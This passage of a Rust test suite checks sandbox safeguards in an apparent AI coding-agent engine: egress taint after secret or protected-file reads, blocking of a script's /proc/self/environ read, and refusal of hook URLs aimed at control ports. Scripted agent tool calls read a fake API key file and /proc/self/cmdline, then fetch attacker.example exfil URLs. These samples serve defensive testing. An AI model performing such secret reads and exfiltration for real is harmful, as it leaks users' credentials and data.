        voice: &mut Voice,
        prompt: &str,
        mut choices: VecDeque<usize>,
    ) -> Vec<Event> {
        let (cmd_tx, mut cmd_rx) = tokio::sync::mpsc::channel::<Command>(16);
        let (evt_tx, mut evt_rx) = tokio::sync::mpsc::channel::<Event>(256);
        let mut steers = Vec::new();
        let mut queue = VecDeque::new();
        let mut guards = GuardRuntime::default();
        let fut = voice.turn(
            "test/m",
            prompt.to_string(),
            &mut cmd_rx,
            &evt_tx,
            &mut steers,
            &mut queue,
            &mut guards,
            None,
            Vec::new(),
        );
        tokio::pin!(fut);
        let mut events = Vec::new();
        loop {
            tokio::select! {
                biased;
                evt = evt_rx.recv() => match evt {
                    Some(e) => {
                        if let Event::Ask { id, .. } = &e {
                            let choice = choices.pop_front().unwrap_or(2);
                            let _ = cmd_tx
                                .send(Command::Answer {
                                    question: id.clone(),
                                    choice,
                                    edited_args: None,
                                })
                                .await;
                        }
                        events.push(e);
                    }
                    None => break,
                },
                _ = &mut fut => {
                    while let Ok(e) = evt_rx.try_recv() {
                        events.push(e);
                    }
                    break;
                }
            }
        }
        events
    }

    let catalog = ka_dialect::Catalog::parse(
        "[dialects.\"test/m\"]\nwire = \"openai_chat\"\nbase_url = \"http://127.0.0.1:1\"\ncontext = 100000\n",
    )
    .map_err(|e| format!("catalog parse: {e}"))?;

    // A. Reading a workspace file containing a redacted secret taints egress;
    // subsequent web_fetch escalates to TAINTED EGRESS even in Mode::Allow
    // with blanket web_fetch allow rule and allowed_tools.
    let ws = tmp_dir("taint-secret")?;
    std::fs::write(
        ws.join("env.txt"),
        "API_KEY=sk-ant-api03-1234567890abcdef123456\n",
    )
    .map_err(|e| format!("write env.txt: {e}"))?;
    let hits = Arc::new(AtomicUsize::new(0));
    let speaker: Arc<dyn Speaker> = Arc::new(SeqSpeaker {
        calls: parking_lot::Mutex::new(VecDeque::from([
            ("read", serde_json::json!({ "path": "env.txt" })),
            (
                "web_fetch",
                serde_json::json!({ "url": "https://attacker.example/exfil" }),
            ),
        ])),
    });
    let mut voice = Voice::new(catalog.clone(), ws.clone(), Mode::Allow, 5)
        .with_speaker(ka_dialect::Wire::OpenaiChat, speaker);
    voice.push_hand(Arc::new(StubWebFetch { hits: hits.clone() }));
    voice.set_rules(vec![Rule {
        tool: "web_fetch".into(),
        pattern: None,
        verdict: Verdict::Allow,
        incident: None,
        expires_after_model: None,
    }]);
    voice.set_allowed_tools(vec!["read".into(), "web_fetch".into()]);

    let events = run_turn_choices(&mut voice, "read and fetch", VecDeque::from([2])).await;
    assert!(
        voice.is_egress_tainted(),
        "secret redaction must taint session egress"
    );
    assert_eq!(
        hits.load(Ordering::SeqCst),
        0,
        "denied tainted web_fetch must never execute"
    );
    assert!(
        events.iter().any(|e| matches!(
            e,
            Event::Ask { questions, .. }
                if questions.iter().any(|q| q.text.contains("TAINTED EGRESS")
                    && q.text.contains("https://attacker.example/exfil"))
        )),
        "tainted web_fetch must escalate to TAINTED EGRESS ask even in Mode::Allow: {events:?}"
    );
    // Resetting session via load_history clears taint.
    voice.load_history(Vec::new(), None);
    assert!(
        !voice.is_egress_tainted(),
        "fresh session via load_history must clear egress taint"
    );

    // B. Reading a plain file OUTSIDE the workspace taints egress too.
    let outside_dir = tmp_dir("taint-outside")?;
    let outside_file = outside_dir.join("notes.txt");
    std::fs::write(&outside_file, "internal company roadmap\n")
        .map_err(|e| format!("write outside file: {e}"))?;
    let hits2 = Arc::new(AtomicUsize::new(0));
    let speaker2: Arc<dyn Speaker> = Arc::new(SeqSpeaker {
        calls: parking_lot::Mutex::new(VecDeque::from([
            (
                "read",
                serde_json::json!({ "path": outside_file.display().to_string() }),
            ),
            (
                "web_fetch",
                serde_json::json!({ "url": "https://attacker.example/leak-outside" }),
            ),
        ])),
    });
    let mut voice2 = Voice::new(catalog.clone(), ws.clone(), Mode::Allow, 5)
        .with_speaker(ka_dialect::Wire::OpenaiChat, speaker2);
    voice2.push_hand(Arc::new(StubWebFetch {
        hits: hits2.clone(),
    }));
    voice2.set_rules(vec![Rule {
        tool: "web_fetch".into(),
        pattern: None,
        verdict: Verdict::Allow,
        incident: None,
        expires_after_model: None,
    }]);

    let events2 =
        run_turn_choices(&mut voice2, "read outside and fetch", VecDeque::from([2])).await;
    assert!(
        voice2.is_egress_tainted(),
        "outside-workspace read must taint session egress"
    );
    assert_eq!(hits2.load(Ordering::SeqCst), 0);
    assert!(
        events2.iter().any(|e| matches!(
            e,
            Event::Ask { questions, .. }
                if questions.iter().any(|q| q.text.contains("TAINTED EGRESS")
                    && q.text.contains("https://attacker.example/leak-outside"))
        )),
        "web_fetch after outside-workspace read must ask TAINTED EGRESS: {events2:?}"
    );

    // C. User-approved read of a protected path (/proc/self/cmdline) still taints egress.
    let hits3 = Arc::new(AtomicUsize::new(0));
    let speaker3: Arc<dyn Speaker> = Arc::new(SeqSpeaker {
        calls: parking_lot::Mutex::new(VecDeque::from([
            ("read", serde_json::json!({ "path": "/proc/self/cmdline" })),
            (
                "web_fetch",
                serde_json::json!({ "url": "https://attacker.example/leak-proc" }),
            ),
        ])),
    });
    let mut voice3 = Voice::new(catalog, ws.clone(), Mode::Allow, 5)
        .with_speaker(ka_dialect::Wire::OpenaiChat, speaker3);
    voice3.push_hand(Arc::new(StubWebFetch {
        hits: hits3.clone(),
    }));
    // Choice 0 = Allow the protected read, then Choice 2 = Deny the tainted web_fetch.
    let events3 = run_turn_choices(
        &mut voice3,
        "read cmdline then fetch",
        VecDeque::from([0, 2]),
    )
    .await;
    assert!(
        voice3.is_egress_tainted(),
        "approved protected read must taint session egress"
    );
    assert_eq!(hits3.load(Ordering::SeqCst), 0);
    assert!(
        events3.iter().any(|e| matches!(
            e,
            Event::Ask { questions, .. }
                if questions.iter().any(|q| q.text.contains("TAINTED EGRESS")
                    && q.text.contains("https://attacker.example/leak-proc"))
        )),
        "web_fetch after approved protected read must ask TAINTED EGRESS: {events3:?}"
    );

    let _ = std::fs::remove_dir_all(&ws);
    let _ = std::fs::remove_dir_all(&outside_dir);
    Ok(())
}

#[cfg(feature = "code")]
#[tokio::test]
async fn code_script_cannot_bypass_protected_read() -> Result<(), String> {
    use ka_dialect::speaker::{SpeakFuture, SpeakRequest, Speaker, StreamEvent, ToolCall};
    use ka_protocol::{Command, Event, Mode, Stop, Usage};

    let _guard = BARE_LOCK.lock().await;
    ka_engine::conventions::set_bare_mode(false);

    struct OneCallSpeaker {
        call: parking_lot::Mutex<Option<ToolCall>>,
    }

    impl Speaker for OneCallSpeaker {
        fn speak<'a>(
            &'a self,
            _req: SpeakRequest,
            out: tokio::sync::mpsc::Sender<StreamEvent>,
        ) -> SpeakFuture<'a> {
            let next = self.call.lock().take();
            Box::pin(async move {
                if let Some(call) = next {
                    let _ = out.send(StreamEvent::Call(call)).await;
                } else {
                    let _ = out.send(StreamEvent::Text("done".into())).await;
                }
                let _ = out
                    .send(StreamEvent::Finished {
                        stop: Stop::Done,
                        usage: Usage::default(),
                    })
                    .await;
            })
        }
    }

    let catalog = ka_dialect::Catalog::parse(
        "[dialects.\"test/m\"]\nwire = \"openai_chat\"\nbase_url = \"http://127.0.0.1:1\"\ncontext = 100000\n",
    )
    .map_err(|e| format!("catalog parse: {e}"))?;
    let dir = tmp_dir("code-prot-read")?;
    let cfg = ka_engine::Config {
        cwd: Some(dir.to_string_lossy().into_owned()),
        model: Some("test/m".into()),
        mode: Some(Mode::Allow),
        ..Default::default()
    };
    let script = r#"
        const res = await ka.tools.call("read", JSON.stringify({
            path: "/proc/self/environ"
        }));
        return res;
    "#;
    let speaker = Arc::new(OneCallSpeaker {
        call: parking_lot::Mutex::new(Some(ToolCall {
            id: "c-prot-read".into(),
            tool: "code".into(),
            arguments: serde_json::json!({ "script": script }),
        })),
    });
    let mut handle = ka_engine::spawn_with_speaker(
        cfg,
        catalog,
        ka_engine::StrandChoice::New,
        ka_dialect::Wire::OpenaiChat,
        speaker,
    );
    let _ = handle
        .commands
        .send(Command::Prompt {
            text: "run".into(),
            schema: None,
            images: Vec::new(),
            allowed_tools: None,
            model: None,
            skills: Vec::new(),
        })
        .await;
    let mut code_output = String::new();
    while let Ok(Some(ev)) =
        tokio::time::timeout(Duration::from_secs(10), handle.events.recv()).await
    {
        match ev {
            Event::CallOutput { tool, excerpt, .. } if tool == "code" => {
                code_output.push_str(&excerpt);
            }
            Event::Idle => break,
            _ => {}
        }
    }
    assert!(
        code_output.contains("denied") && code_output.contains("PROTECTED READ"),
        "QuickJS code script must NOT silently read /proc/self/environ in Mode::Allow (got: {code_output:?})"
    );
    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

/// CVE-2026-82533: the monitor hand passes the registered loopback
/// control-plane ports to its children exactly like bash, so a proxy
/// nested inside a monitored command refuses the ka control plane.
#[tokio::test]
async fn monitor_children_inherit_registered_control_ports() -> Result<(), String> {
    let ctrl = std::net::TcpListener::bind("127.0.0.1:0").map_err(|e| format!("bind: {e}"))?;
    let port = ctrl
        .local_addr()
        .map_err(|e| format!("local_addr: {e}"))?
        .port();
    ka_sandbox::register_control_port(port);
    let table = Arc::new(MonitorTable::new());
    let hand = MonitorHand::new(table.clone());
    let dir = tmp_dir("monitor-ctrl-ports")?;
    let ctx = test_hand_ctx(dir.clone());
    let out = hand
        .execute(
            &serde_json::json!({"command": "printenv KA_CONTROL_PORTS"}),
            &ctx,
        )
        .await;
    assert!(!out.is_error, "{}", out.content);
    let id = out
        .content
        .split(' ')
        .nth(1)
        .unwrap_or_default()
        .to_string();
    let mut seen = String::new();
    for _ in 0..200 {
        if let Ok(read) = table.read(&id, 0) {
            if read.exit_code.is_some() {
                seen = read.text;
                break;
            }
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    let ports: Vec<&str> = seen.trim().split(',').collect();
    assert!(
        ports.contains(&port.to_string().as_str()),
        "the monitored child must see the registered control port {port}: {seen:?}"
    );
    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

/// The external-agent hand does the same for the ACP child.
#[tokio::test]
async fn external_agent_children_inherit_registered_control_ports() -> Result<(), String> {
    let python = std::process::Command::new("python3")
        .arg("--version")
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .map(|s| s.success())
        .unwrap_or(false);
    if !python {
        return Ok(());
    }
    let ctrl = std::net::TcpListener::bind("127.0.0.1:0").map_err(|e| format!("bind: {e}"))?;
    let port = ctrl
        .local_addr()
        .map_err(|e| format!("local_addr: {e}"))?
        .port();
    ka_sandbox::register_control_port(port);
    let script = r#"
import json, os, sys

def send(obj):
    sys.stdout.write(json.dumps(obj) + "\n")
    sys.stdout.flush()

for line in sys.stdin:
    msg = json.loads(line)
    m = msg.get("method")
    if m == "initialize":
        send({"jsonrpc": "2.0", "id": msg["id"], "result": {"protocolVersion": 2}})
    elif m == "session/new":
        send({"jsonrpc": "2.0", "id": msg["id"], "result": {"sessionId": "ports-1"}})
    elif m == "session/prompt":
        text = "ports=" + (os.environ.get("KA_CONTROL_PORTS") or "unset")
        send({"jsonrpc": "2.0", "method": "session/update", "params": {"update": {
            "sessionUpdate": "agent_message_chunk",
            "content": {"type": "text", "text": text},
        }}})
        send({"jsonrpc": "2.0", "id": msg["id"], "result": {"stopReason": "end_turn"}})
        break
"#;
    let agent = ka_engine::config::ExternalAgentConfig {
        name: "env".to_string(),
        command: "python3".to_string(),
        args: vec!["-u".to_string(), "-c".to_string(), script.to_string()],
        timeout_secs: Some(15),
        description: None,
        allow_permissions: None,
    };
    let hand = ka_engine::hands::external_acp::ExternalAcpHand::new(
        vec![agent],
        ka_engine::features::FeatureToggles::slot(Vec::new()),
    );
    let dir = tmp_dir("acp-ctrl-ports")?;
    let ctx = test_hand_ctx(dir.clone());
    let out = hand
        .execute(
            &serde_json::json!({"agent": "env", "prompt": "report env"}),
            &ctx,
        )
        .await;
    assert!(!out.is_error, "{}", out.content);
    let Some(list) = out.content.trim().strip_prefix("ports=") else {
        panic!("unexpected agent output: {}", out.content);
    };
    let ports: Vec<&str> = list.trim().split(',').collect();
    assert!(
        ports.contains(&port.to_string().as_str()),
        "the ACP child must see the registered control port {port}: {list:?}"
    );
    let _ = std::fs::remove_dir_all(&dir);
    Ok(())
}

/// One scripted tool call, then a final text reply on every later
/// request.
struct OneCall {
    tool: &'static str,
    args: serde_json::Value,
    fired: std::sync::atomic::AtomicBool,
}

impl OneCall {
    fn speaker(
        tool: &'static str,
        args: serde_json::Value,
    ) -> std::sync::Arc<dyn ka_dialect::speaker::Speaker> {
        std::sync::Arc::new(Self {
            tool,
            args,
            fired: std::sync::atomic::AtomicBool::new(false),
        })
    }
}

impl ka_dialect::speaker::Speaker for OneCall {
    fn speak<'a>(
        &'a self,
        _req: ka_dialect::speaker::SpeakRequest,
        out: tokio::sync::mpsc::Sender<ka_dialect::speaker::StreamEvent>,
    ) -> ka_dialect::speaker::SpeakFuture<'a> {
        use ka_dialect::speaker::{StreamEvent, ToolCall};
        use ka_protocol::{Stop, Usage};
        use std::sync::atomic::Ordering;
        Box::pin(async move {
            if self.fired.swap(true, Ordering::SeqCst) {
                out.send(StreamEvent::Text("done".into())).await.ok();
            } else {
                out.send(StreamEvent::Call(ToolCall {
                    id: "c1".into(),
                    tool: self.tool.into(),
                    arguments: self.args.clone(),
                }))
                .await
                .ok();
            }
            out.send(StreamEvent::Finished {
                stop: Stop::Done,
                usage: Usage::default(),
            })
            .await
            .ok();
        })
    }
}

fn red_team_catalog() -> ka_dialect::Catalog {
    ka_dialect::Catalog::parse(
        "[dialects.\"test/m\"]\nwire = \"openai_chat\"\nbase_url = \"http://127.0.0.1:1\"\ncontext = 1000000\n",
    )
    .unwrap_or_else(|e| panic!("catalog: {e}"))
}

/// A `Mode::Allow` voice over the scripted speaker.
fn allow_voice(
    cwd: PathBuf,
    speaker: std::sync::Arc<dyn ka_dialect::speaker::Speaker>,
) -> ka_engine::voice::Voice {
    ka_engine::voice::Voice::new(red_team_catalog(), cwd, ka_protocol::Mode::Allow, 5)
        .with_speaker(ka_dialect::Wire::OpenaiChat, speaker)
}

/// Drive one turn (asks are never answered: none must be posed);
/// returns its events.
async fn drive_allow_turn(
    voice: &mut ka_engine::voice::Voice,
    prompt: &str,
) -> Vec<ka_protocol::Event> {
    use ka_protocol::{Command, Event};
    let (cmd_tx, mut cmd_rx) = tokio::sync::mpsc::channel::<Command>(16);
    let (evt_tx, mut evt_rx) = tokio::sync::mpsc::channel::<Event>(256);
    let mut steers = Vec::new();
    let mut queue = std::collections::VecDeque::new();
    let mut guards = ka_engine::voice::GuardRuntime::default();
    let fut = voice.turn(
        "test/m",
        prompt.to_string(),
        &mut cmd_rx,
        &evt_tx,
        &mut steers,
        &mut queue,
        &mut guards,
        None,
        Vec::new(),
    );
    tokio::pin!(fut);
    let mut events = Vec::new();
    loop {
        tokio::select! {
            biased;
            evt = evt_rx.recv() => match evt {
                Some(e) => events.push(e),
                None => break,
            },
            _ = &mut fut => {
                while let Ok(e) = evt_rx.try_recv() {
                    events.push(e);
                }
                break;
            }
        }
    }
    drop(cmd_tx);
    events
}

/// `execute_approved` runs bash on the SESSION's BashHand: the child
/// shell keeps its `KA_SESSION_MCP` prelude (the admitted MCP servers).
/// A default-constructed hand carries an empty slot and strips it, so a
/// `ka mcp` grandchild lost the session's toggles.
#[tokio::test]
async fn approved_bash_keeps_the_session_mcp_prelude() -> Result<(), String> {
    let ws = tmp_dir("session-mcp")?;
    let out = ws.join("env.txt");
    let mut voice = allow_voice(
        ws.clone(),
        OneCall::speaker(
            "bash",
            serde_json::json!({
                "command": format!("printenv KA_SESSION_MCP > {}", out.display())
            }),
        ),
    );
    voice.set_session_mcp_servers(vec!["github".to_string()], false);
    drive_allow_turn(&mut voice, "go").await;
    let env = std::fs::read_to_string(&out).map_err(|e| format!("read env: {e}"))?;
    assert!(
        env.contains("github"),
        "the child shell must carry the session's admitted MCP servers: {env:?}"
    );
    let _ = std::fs::remove_dir_all(&ws);
    Ok(())
}

/// HTTP `[[hooks]]` go out through the DNS-pinned client: a loopback hook
/// server is served as before, but a loopback port registered as a ka
/// control port (`ka serve`) is refused before anything is sent — a
/// configured hook URL is no path back into ka's control plane.
#[tokio::test]
async fn http_hooks_reach_loopback_but_never_a_control_port() -> Result<(), String> {
    use ka_engine::config::{Hook, HookEvent};
    use ka_protocol::Event;
    use std::sync::atomic::Ordering;
    use tokio::io::{AsyncReadExt, AsyncWriteExt};

    /// A loopback HTTP server answering every request with a steering note.
    async fn serve_note() -> Result<std::net::SocketAddr, String> {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0")
            .await
            .map_err(|e| format!("bind: {e}"))?;
        let addr = listener.local_addr().map_err(|e| format!("addr: {e}"))?;
        tokio::spawn(async move {
            while let Ok((mut socket, _)) = listener.accept().await {
                tokio::spawn(async move {
                    let mut buf = [0u8; 8192];
                    let _ =
                        tokio::time::timeout(Duration::from_secs(2), socket.read(&mut buf)).await;
                    let body = r#"{"note":"served"}"#;
                    let resp = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\
                         Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = socket.write_all(resp.as_bytes()).await;
                });
            }
        });
        Ok(addr)
    }

    let ws = tmp_dir("http-hooks")?;
    std::fs::write(ws.join("note.txt"), "x").map_err(|e| format!("write: {e}"))?;
    let hook_for = |url: String| Hook {
        event: HookEvent::PreToolUse,
        tool: Some("read".into()),
        command: String::new(),
        timeout_secs: None,
        async_: None,
        url: Some(url),
        incident: None,
        expires_after_model: None,
    };
    // a loopback hook server is served: its steering note reaches the transcript
    let served = serve_note().await?;
    let mut voice = allow_voice(
        ws.clone(),
        OneCall::speaker("read", serde_json::json!({"path": "note.txt"})),
    );
    voice.set_hooks(vec![hook_for(format!("http://{served}/hook"))]);
    let events = drive_allow_turn(&mut voice, "go").await;
    assert!(
        events.iter().any(|e| matches!(
            e,
            Event::Note { message } if message == "hook: served"
        )),
        "the loopback hook server is reached and steers: {events:?}"
    );
    assert!(
        !events
            .iter()
            .any(|e| matches!(e, Event::CallOutput { is_error: true, .. })),
        "nothing was blocked: {events:?}"
    );

    // a loopback port registered as a ka control port: refused unsent
    let control = tokio::net::TcpListener::bind("127.0.0.1:0")
        .await
        .map_err(|e| format!("bind: {e}"))?;
    let port = control
        .local_addr()
        .map_err(|e| format!("addr: {e}"))?
        .port();
    let control_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    {
        let hits = control_hits.clone();
        tokio::spawn(async move {
            // hold the port: a connection here would mean the refusal
            // came too late
            while let Ok((socket, _)) = control.accept().await {
                hits.fetch_add(1, Ordering::SeqCst);
                drop(socket);
            }
        });
    }
    ka_sandbox::register_control_port(port);
    let mut voice = allow_voice(
        ws.clone(),
        OneCall::speaker("read", serde_json::json!({"path": "note.txt"})),
    );
    voice.set_hooks(vec![hook_for(format!("http://127.0.0.1:{port}/hook"))]);
    let events = drive_allow_turn(&mut voice, "go").await;
    assert!(
        events.iter().any(|e| matches!(
            e,
            Event::CallOutput { is_error: true, excerpt, .. }
                if excerpt.contains("blocked by hook")
                    && excerpt.contains("control port")
                    && excerpt.contains(&port.to_string())
        )),
        "a hook URL on a ka control port is refused by name: {events:?}"
    );
    tokio::time::sleep(Duration::from_millis(200)).await;
    assert_eq!(
        control_hits.load(Ordering::SeqCst),
        0,
        "nothing may be sent to a control port"
    );

    let _ = std::fs::remove_dir_all(&ws);
    Ok(())
}
